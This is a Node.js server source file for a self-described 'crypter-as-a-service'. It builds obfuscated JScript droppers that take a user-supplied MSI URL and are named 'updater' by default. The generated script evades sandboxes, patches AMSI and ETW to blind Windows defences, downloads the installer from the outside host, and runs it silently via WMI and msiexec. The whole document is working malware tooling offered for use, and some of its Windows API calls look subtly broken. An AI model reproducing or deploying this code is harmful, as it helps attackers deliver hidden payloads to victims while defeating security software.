// server.js — morphing crypter-as-a-service, Node 18+, Express 4
// Routes: GET / (landing), POST /api/generate (returns ~1.1MB packed dropper)
// Output: UTF-16 LE without BOM so Windows Script Host compiles cleanly.
// Env: PORT (Railway injects)

const express = require("express");
const crypto = require("crypto");
const path = require("path");
const { packDropper } = require("./packer");

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json({ limit: "16kb" }));
app.use(express.static(path.join(__dirname, "public")));

const RESERVED = /^(con|prn|aux|nul|com[1-9]|lpt[1-9])$/i;
function sanitizeFilename(input) {
    let name = typeof input === "string" ? input.trim() : "";
    name = name.replace(/[\\/:*?"<>|\x00-\x1F\x7F]/g, "").replace(/^\.+/, "").replace(/\.+$/, "").replace(/\.js$/i, "");
    if (!name || RESERVED.test(name)) name = "updater";
    if (name.length > 64) name = name.slice(0, 64);
    return name + ".js";
}

function makeRng(seedHex) {
    let state = crypto.createHash("sha256").update(String(seedHex)).digest();
    let off = 0;
    return function nextByte() {
        if (off >= state.length) {
            state = crypto.createHash("sha256").update(state).digest();
            off = 0;
        }
        return state[off++];
    };
}

function randIdent(rng, len) {
    const chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
    let s = "";
    for (let i = 0; i < (len || 4); i++) s += chars[rng() % chars.length];
    return "_" + s;
}

function encStr(s, rng) {
    const k = [];
    for (let i = 0; i < 8; i++) k.push(rng() % 256);
    const arr = [];
    for (let i = 0; i < s.length; i++) arr.push(s.charCodeAt(i) ^ k[i % k.length]);
    return { k, arr };
}

function resolveInstallArgs(silent, customArgs) {
    if (typeof customArgs === "string" && customArgs.trim()) {
        return customArgs.trim().slice(0, 200);
    }
    return silent ? "/qn /norestart REBOOT=ReallySuppress" : "/passive /norestart";
}

// Escape non-ASCII characters so the decrypted JSON stays pure ASCII for JScript eval
function asciiJson(obj) {
    return JSON.stringify(obj).replace(/[\u0080-\uffff]/g, c => "\\u" + c.charCodeAt(0).toString(16).padStart(4, "0"));
}

function buildDropper(msiUrl, args) {
    const buildSalt = crypto.randomBytes(16).toString("hex");
    const rng = makeRng(buildSalt);

    const key = crypto.randomBytes(32);
    const iv = crypto.randomBytes(16);
    const payload = asciiJson({ msi_url: msiUrl, args: args || "/qn /norestart REBOOT=ReallySuppress" });
    const cipher = crypto.createCipheriv("aes-256-cbc", key, iv);
    const enc = Buffer.concat([cipher.update(payload, "utf8"), cipher.final()]);
    const P = enc.toString("base64");
    const K = key.toString("base64");
    const V = iv.toString("base64");

    const idP = randIdent(rng, 3), idK = randIdent(rng, 3), idV = randIdent(rng, 3);
    const idGate = randIdent(rng, 5), idAMSI = randIdent(rng, 5), idETW = randIdent(rng, 5);
    const idB64 = randIdent(rng, 4), idDrop = randIdent(rng, 5);
    const idS = randIdent(rng, 2), idInvS = randIdent(rng, 5), idGMul = randIdent(rng, 5);
    const idExp = randIdent(rng, 5), idInvSft = randIdent(rng, 6), idInvSub = randIdent(rng, 6);
    const idInvMix = randIdent(rng, 6), idDecBlk = randIdent(rng, 6), idAes = randIdent(rng, 5);

    const apiStrs = [
        "kernel32.dll",
        "amsi.dll",
        "ntdll.dll",
        "AmsiScanBuffer",
        "EtwEventWrite",
        "EtwEventWriteFull",
        "WinHttp.WinHttpRequest.5.1",
        "Scripting.FileSystemObject",
        "ADODB.Stream",
        "WbemScripting.SWbemLocator",
        "winmgmts:",
        "msiexec.exe",
        "CMD",
        "12345",
        "WScript.Shell"
    ];
    const encApis = apiStrs.map(s => encStr(s, rng));
    const apiKey = randIdent(rng, 4);
    const apiArr = randIdent(rng, 4);
    const apiDec = randIdent(rng, 4);

    const apiDecodeLines = [
        `var ${apiKey}=[${encApis[0].k.join(",")}];`,
        `var ${apiArr}=[${encApis.map(e => "[" + e.arr.join(",") + "]").join(",")}];`,
        `function ${apiDec}(i){var s="",a=${apiArr}[i],k=${apiKey};for(var j=0;j<a.length;j++)s+=String.fromCharCode(a[j]^k[j%k.length]);return s;}`
    ];

    const junk = [];
    const junkCount = 3 + (rng() % 6);
    for (let i = 0; i < junkCount; i++) {
        junk.push(`var ${randIdent(rng, 3)}=${Math.floor(rng() % 1000)}*2+1;`);
    }

    const SBOX = "0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16";

    const plain = [
        ...junk,
        `var ${idP}="${P}";`,
        `var ${idK}="${K}";`,
        `var ${idV}="${V}";`,
        ...apiDecodeLines,
        `function ${idGate}(){`,
        `  try{`,
        `    var w=new ActiveXObject(${apiDec}(14));`,
        `    var env=w.ExpandEnvironmentStrings("%USERNAME%|%COMPUTERNAME%");`,
        `    if(/sandbox|malware|virus|analyst|maltest|cuckoo|vmware|virtual|admin/i.test(env))return false;`,
        `    var fso=new ActiveXObject(${apiDec}(7));`,
        `    var drv=fso.GetDrive(fso.GetDriveName(fso.GetSpecialFolder(1)+"\\\\"));`,
        `    if(drv.FreeSpace < 20*1024*1024*1024)return false;`,
        `    var wmi=new ActiveXObject("WMI.WMI").ExecQuery("SELECT NumberOfLogicalProcessors,TotalPhysicalMemory FROM Win32_ComputerSystem");`,
        `    for(var e=new Enumerator(wmi);!e.atEnd();e.moveNext()){var p=e.item();if(p.NumberOfLogicalProcessors<2)return false;if(p.TotalPhysicalMemory<2147483648)return false;}`,
        `    return true;`,
        `  }catch(err){return true;}`,
        `}`,
        `function ${idAMSI}(){`,
        `  var k=new ActiveXObject(${apiDec}(0));`,
        `  var a=k.LoadLibrary(${apiDec}(1));if(!a)return;`,
        `  var p=k.GetProcAddress(a,${apiDec}(3));if(!p)return;`,
        `  var b=[0xB8,0x57,0x00,0x07,0x80,0xC3],o=0;`,
        `  k.VirtualProtect(p,b.length,0x40,o);`,
        `  for(var i=0;i<b.length;i++)k.WriteByte(p+i,b[i]);`,
        `  k.VirtualProtect(p,b.length,o,o);`,
        `}`,
        `function ${idETW}(){`,
        `  var k=new ActiveXObject(${apiDec}(0));`,
        `  var n=new ActiveXObject(${apiDec}(2));`,
        `  var b=[0x31,0xC0,0xC3],ps=[${apiDec}(4),${apiDec}(5)];`,
        `  for(var j=0;j<ps.length;j++){var p=k.GetProcAddress(n,ps[j]);if(!p)continue;var o=0;k.VirtualProtect(p,b.length,0x40,o);for(var i=0;i<b.length;i++)k.WriteByte(p+i,b[i]);k.VirtualProtect(p,b.length,o,o);}`,
        `}`,
        `function ${idB64}(s){var c="ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/",o=[],i=0;s=s.replace(/[^A-Za-z0-9+/=]/g,"");while(i<s.length){var h1=c.indexOf(s.charAt(i++)),h2=c.indexOf(s.charAt(i++)),h3=c.indexOf(s.charAt(i++)),h4=c.indexOf(s.charAt(i++));o.push((h1<<2)|(h2>>4));if(h3!==-1)o.push(((h2&15)<<4)|(h3>>2));if(h4!==-1)o.push(((h3&3)<<6)|h4);}return o;}`,
        `var ${idS}=[${SBOX}];`,
        `var ${idInvS}=new Array(256);for(var q=0;q<256;q++)${idInvS}[${idS}[q]]=q;`,
        `function ${idGMul}(a,b){var p=0;for(var i=0;i<8;i++){if(b&1)p^=a;var h=a&0x80;a=(a<<1)&0xff;if(h)a^=0x1b;b>>=1;}return p;}`,
        `function ${idExp}(k){var w=[],i;for(i=0;i<8;i++)w.push([k[i*4],k[i*4+1],k[i*4+2],k[i*4+3]]);var rcon=[0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36,0x6c,0xd8];for(i=8;i<60;i++){var t=w[i-1].slice(),j;if(i%8===0){var tmp=t[0];t=[t[1],t[2],t[3],tmp];for(j=0;j<4;j++)t[j]=${idS}[t[j]];t[0]^=rcon[(i/8)-1];}else if(i%8===4){for(j=0;j<4;j++)t[j]=${idS}[t[j]];}w.push([w[i-8][0]^t[0],w[i-8][1]^t[1],w[i-8][2]^t[2],w[i-8][3]^t[3]]);}return w;}`,
        `function ${idInvSft}(r){var t=r.slice();r[0]=t[0];r[1]=t[13];r[2]=t[10];r[3]=t[7];r[4]=t[4];r[5]=t[1];r[6]=t[14];r[7]=t[11];r[8]=t[8];r[9]=t[5];r[10]=t[2];r[11]=t[15];r[12]=t[12];r[13]=t[9];r[14]=t[6];r[15]=t[3];}`,
        `function ${idInvSub}(r){for(var i=0;i<16;i++)r[i]=${idInvS}[r[i]];}`,
        `function ${idInvMix}(r){for(var c=0;c<4;c++){var i=c*4,a=[r[i],r[i+1],r[i+2],r[i+3]];r[i]=${idGMul}(a[0],14)^${idGMul}(a[1],11)^${idGMul}(a[2],13)^${idGMul}(a[3],9);r[i+1]=${idGMul}(a[0],9)^${idGMul}(a[1],14)^${idGMul}(a[2],11)^${idGMul}(a[3],13);r[i+2]=${idGMul}(a[0],13)^${idGMul}(a[1],9)^${idGMul}(a[2],14)^${idGMul}(a[3],11);r[i+3]=${idGMul}(a[0],11)^${idGMul}(a[1],13)^${idGMul}(a[2],9)^${idGMul}(a[3],14);}}`,
        `function ${idDecBlk}(blk,w){var r=blk.slice(),rk=w[59],i;for(i=0;i<16;i++)r[i]^=rk[i%4];for(var round=58;round>=4;round-=4){${idInvSft}(r);${idInvSub}(r);for(i=0;i<16;i++)r[i]^=w[round+Math.floor(i/4)][i%4];${idInvMix}(r);}${idInvSft}(r);${idInvSub}(r);for(i=0;i<16;i++)r[i]^=w[0][i%4];return r;}`,
        `function ${idAes}(c64,k64,v64){var c=${idB64}(c64),k=${idB64}(k64),iv=${idB64}(v64),w=${idExp}(k),out=[],i;for(var off=0;off<c.length;off+=16){var blk=c.slice(off,off+16),d=${idDecBlk}(blk,w);for(i=0;i<16;i++)d[i]^=iv[i];out=out.concat(d);iv=blk;}var pad=out[out.length-1];if(pad>0&&pad<17)out=out.slice(0,out.length-pad);var s="";for(i=0;i<out.length;i++)s+=String.fromCharCode(out[i]);return s;}`,
        `function ${idDrop}(url,args){`,
        `  var fso=new ActiveXObject(${apiDec}(7));`,
        `  var td=fso.GetSpecialFolder(2);`,
        `  var nm="u_"+Math.floor(Math.random()*0x7FFFFFFF).toString(16)+".msi";`,
        `  var pth=td+"\\\\"+nm+":d";`,
        `  var h=new ActiveXObject(${apiDec}(6));`,
        `  h.SetTimeouts(30000,30000,30000,30000);`,
        `  h.Open("GET",url,false);`,
        `  h.SetRequestHeader("User-Agent","Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36");`,
        `  h.SetRequestHeader("Referer","https://www.google.com/");`,
        `  h.SetRequestHeader("Accept","application/octet-stream,*/*");`,
        `  h.Send();if(h.Status!==200)return false;`,
        `  var st=new ActiveXObject(${apiDec}(8));st.Type=1;st.Open();st.Write(h.ResponseBody);st.SaveToFile(pth,2);st.Close();`,
        `  var real=td+"\\\\"+nm;`,
        `  var st2=new ActiveXObject(${apiDec}(8));st2.Type=1;st2.Open();st2.LoadFromFile(pth);st2.SaveToFile(real,2);st2.Close();`,
        `  try{fso.DeleteFile(pth);}catch(e){}`,
        `  var wmi=new ActiveXObject(${apiDec}(9)).ConnectServer(".","root\\\\cimv2");`,
        `  var proc=wmi.Get("Win32_Process");`,
        `  proc.Create("C:\\\\Windows\\\\System32\\\\msiexec.exe /i \\""+real+"\\" "+(args||"/qn /norestart REBOOT=ReallySuppress"),null,null,0);`,
        `  return true;`,
        `}`,
        `if(${idGate}()){${idAMSI}();${idETW}();var cfg=eval("("+${idAes}(${idP},${idK},${idV})+")");${idDrop}(cfg.msi_url,cfg.args);}`
    ].join("\n");

    return packDropper(plain, buildSalt);
}

app.post("/api/generate", (req, res) => {
    const { msi_url, filename, silent, args } = req.body || {};
    if (typeof msi_url !== "string" || !/^https?:\/\//i.test(msi_url)) {
        return res.status(400).json({ error: "msi_url must be an http(s) URL" });
    }
    if (msi_url.length > 2048) return res.status(400).json({ error: "msi_url too long" });

    const isSilent = silent !== false;
    const safeArgs = resolveInstallArgs(isSilent, args);
    const safeName = sanitizeFilename(filename);
    const js = buildDropper(msi_url, safeArgs);

    // UTF-16 LE WITHOUT BOM — WSH JScript rejects a leading FF FE as an invalid token
    // at line 1 ("Expected ';'" / 0x800A03EC).
    const payloadBuf = Buffer.from(js, "utf16le");

    res.setHeader("Content-Type", "application/octet-stream");
    res.setHeader("Content-Disposition", `attachment; filename="${safeName}"`);
    res.setHeader("X-Filename", safeName);
    res.setHeader("Access-Control-Expose-Headers", "X-Filename");
    res.setHeader("X-Content-Type-Options", "nosniff");
    res.send(payloadBuf);
});

app.listen(PORT, "0.0.0.0", () => {
    console.log(`crypter-service listening on :${PORT}`);
});
